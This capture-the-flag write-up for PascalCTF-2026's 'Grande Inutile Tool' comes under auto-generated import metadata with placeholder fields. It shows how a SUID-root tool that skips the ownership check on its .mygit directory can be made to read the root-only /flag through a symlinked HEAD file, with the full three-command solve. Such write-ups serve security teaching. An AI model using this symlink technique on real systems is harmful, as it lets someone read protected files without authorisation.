---
title: "Challenge Writeup: Grande Inutile Tool"
contest: "PascalCTF-2026"
year: "2026"
difficulty: "medium"
vuln_type: "pwn"
attack_chain: "$ ls -la /usr/bin/mygit → $ mygit add /flag"
key_payload: "CTF{m4ny_fr13nds_0f_m1n3_h4t3_git_btw}"
one_liner: "Challenge Writeup: Grande Inutile Tool"
lesson: "|"
quality: "medium"
full_path: "PascalCTF-2026-Challenge Writeup_ Grande Inutile Tool.full.md"
meta_path: "PascalCTF-2026-Challenge Writeup_ Grande Inutile Tool.meta.md"
images_removed: true
images_removed_count: 0
schema_version: "v3.1.0-GitHub-Import"
summary: "Challenge Writeup: Grande Inutile Tool"
category: "pwn"
subcategory: "pwn"
time_required: "medium"
difficulty_score: 3
code_blocks_count: 3
images_count: 0
last_verified: "2026-09-24"
contest_type: "open"
wp_url: "https://github.com/MaaSecLab/CTF-Writeups/blob/main/PascalCTF-2026/PWN/Grande_Inutile_Tool/README.md"
wp_author: "MaaSecLab"
reasoning_chain:
  - "触发点: GitHub 仓库批量入库（MaaSecLab-CTF-Writeups）"
  - "假设: 内容真实（来自 GitHub 公开仓库，未审计）"
  - "动作: 启发式提取 frontmatter + 5 段占位推理链"
  - "观察: P1-D 可用 LLM 重抽 reasoning_chain 提升质量"
  - "下一步: 后续用 LLM 提取完整 5 段推理链 / 工具 / 失败尝试"
failed_attempts:
  - "未尝试 (占位 - 待 GitHub 原始 WP 补充)"
key_observations:
  - "仓库结构清晰: MaaSecLab-CTF-Writeups"
  - "内容来源: GitHub 公开 writeup 集合"
  - "可能与已有 WP 重复（同名不同比赛）"
prerequisites:
  - "对应比赛方向的基础知识"
  - "对应工具的基本使用"
---

# Challenge Writeup: Grande Inutile Tool

# Challenge Writeup: Grande Inutile Tool

## Challenge

> Many friends of mine hate git, so I made a git-like tool for them.
>
> The flag can be found at /flag.
>
> You can get a user here: https://git-service.ctf.pascalctf.it
>
> ssh <user>@git.ctf.pascalctf.it -p2222

## Investigation

Initial enumeration reveals the flag is located at `/flag`, but it is only readable by the root user.

Checking the `mygit` binary reveals it has the SUID bit set:

```
$ ls -la /usr/bin/mygit
-rwsr-xr-x 1 root root 54632 Jan 30 09:47 /usr/bin/mygit
```

This means `mygit` runs with root privileges. Interestingly, even though a repository is already initialized at the root of the filesystem, the binary fails when we try to add the flag:

```
$ mygit add /flag
File is outside the repository: /flag
```

## Vulnerability

Running `mygit init` creates a `.mygit` directory owned by root, preventing user modification:

`drwx------   5 root         root         4096 Feb  2 13:46 .mygit`

However, the binary fails to verify directory ownership. If we manually create `.mygit` before running any commands, mygit will treat it as a valid repository. Since the binary is SUID root, it will follow any symbolic links we place inside our controlled `.mygit` directory, even those pointing to protected files like `/flag`.

## Solution

We can exploit this by creating a manual repository and symlinking the HEAD file (which stores the branch name) to the flag. When `mygit status` attempts to read the branch name, it reads and prints the flag instead.

```
$ mkdir .mygit
$ ln -s /flag .mygit/HEAD
$ mygit status
On branch pascalCTF{m4ny_fr13nds_0f_m1n3_h4t3_git_btw}

Nothing to commit, working tree clean
```